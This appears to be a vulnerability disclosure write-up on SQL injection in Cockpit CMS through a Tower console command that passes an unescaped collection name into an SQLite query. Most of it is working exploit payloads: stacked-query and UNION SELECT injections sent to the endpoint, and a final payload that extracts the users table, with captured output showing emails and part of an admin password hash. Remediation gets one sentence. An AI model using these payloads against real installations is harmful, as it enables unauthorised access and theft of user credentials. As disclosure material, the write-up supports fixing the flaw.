# Cockpit CMS: SQL Injection via Tower Console Endpoint



![FixMongoLiteCollectionJson.php source code](../evidence/image1.png)

```
protected function execute(InputInterface $input, OutputInterface $output): int {

        $fix = $input->getOption('fix');
        $db = $input->getArgument('db') ?: 'system';
        $collection = $input->getArgument('collection') ?: 'log';
        
        // ensure .sqlite extension
        if (!str_ends_with($db, '.sqlite')) {
            $db .= '.sqlite';
        }

        $dbPath = $this->app->path("#storage:data/{$db}");

        if (!$dbPath || !file_exists($dbPath)) {
            $output->writeln("<error>Database '{$db}' not found!</error>");
            return Command::FAILURE;
        }

        try {
            $pdo = new PDO("sqlite:$dbPath");
            $pdo->setAttribute(PDO::ATTR_ERRMODE, PDO::ERRMODE_EXCEPTION);
        } catch (\PDOException $e) {
            $output->writeln('<error>Connection failed: ' . $e->getMessage() . '</error>');
            return Command::FAILURE;
        }

        $output->writeln("Scanning '{$collection}' collection in {$db}...");

        // We select rowid and document. We refrain from using any JSON functions in SQL 
        // to avoid triggering the "malformed JSON" error during fetch.
        $stmt = $pdo->query("SELECT rowid as id, document FROM {$collection}");

```

$collection goes straight into the query string. Table names can’t be bound as prepared-statement parameters, so you have to validate or quote them yourself. Something like this works as an argument

Let's Test it, first payload:

```
{"command":"tower system:fix-mongolite-collection-json system log;SELECT/**/'SQLI_CONFIRMED_7f3a'--"}
```

![FixMongoLiteCollectionJson.php source code](../evidence/image3.png)

```
{"command":"tower system:fix-mongolite-collection-json system log/**/WHERE/**/1=0/**/UNION/**/SELECT/**/1,'SQLI_CONFIRMED_7f3a{'--"}
```

![FixMongoLiteCollectionJson.php source code](../evidence/image4.png)


Extracting data:

```
{"command":"tower system:fix-mongolite-collection-json system log/**/WHERE/**/1=0/**/UNION/**/SELECT/**/1,document||'x'/**/FROM/**/users--"}
```

returns:

```
{"success":true,"output":"Scanning 'log\/**\/WHERE\/**\/1=0\/**\/UNION\/**\/SELECT\/**\/1,document||'x'\/**\/FROM\/**\/users--' collection in system.sqlite...\r\n[!] FOUND MALFORMED JSON at rowid: 1\r\n    Error: Syntax error\r\n    Content (first 100 chars): {\"active\":true,\"user\":\"admin\",\"name\":\"Admin\",\"email\":\"admin@test.com\",\"password\":\"$2y$12$RGJ9NDLtX6p\r\n[!] FOUND MALFORMED JSON at rowid: 1\r\n    Error: Syntax error\r\n    Content (first 100 chars): {\"active\":true,\"user\":\"test\",\"email\":\"test@user.local\",\"role\":\"admin\",\"theme\":\"auto\",\"i18n\":\"en\",\"_m\r\n[!] FOUND MALFORMED JSON at rowid: 1\r\n    Error: Syntax error\r\n    Content (first 100 chars): {\"active\":true,\"user\":\"user\",\"email\":\"user@cockpit.local\",\"role\":\"member\",\"theme\":\"auto\",\"i18n\":\"en\"\r\n\r\nScanned 3 rows.\r\nFound 3 bad row(s).\r\n\r\nTo delete these rows, run:\r\nphp cockpit system:fix-mongolite-collection --fix"}
```

![FixMongoLiteCollectionJson.php source code](../evidence/image5.png)

![FixMongoLiteCollectionJson.php source code](../evidence/image6.png)


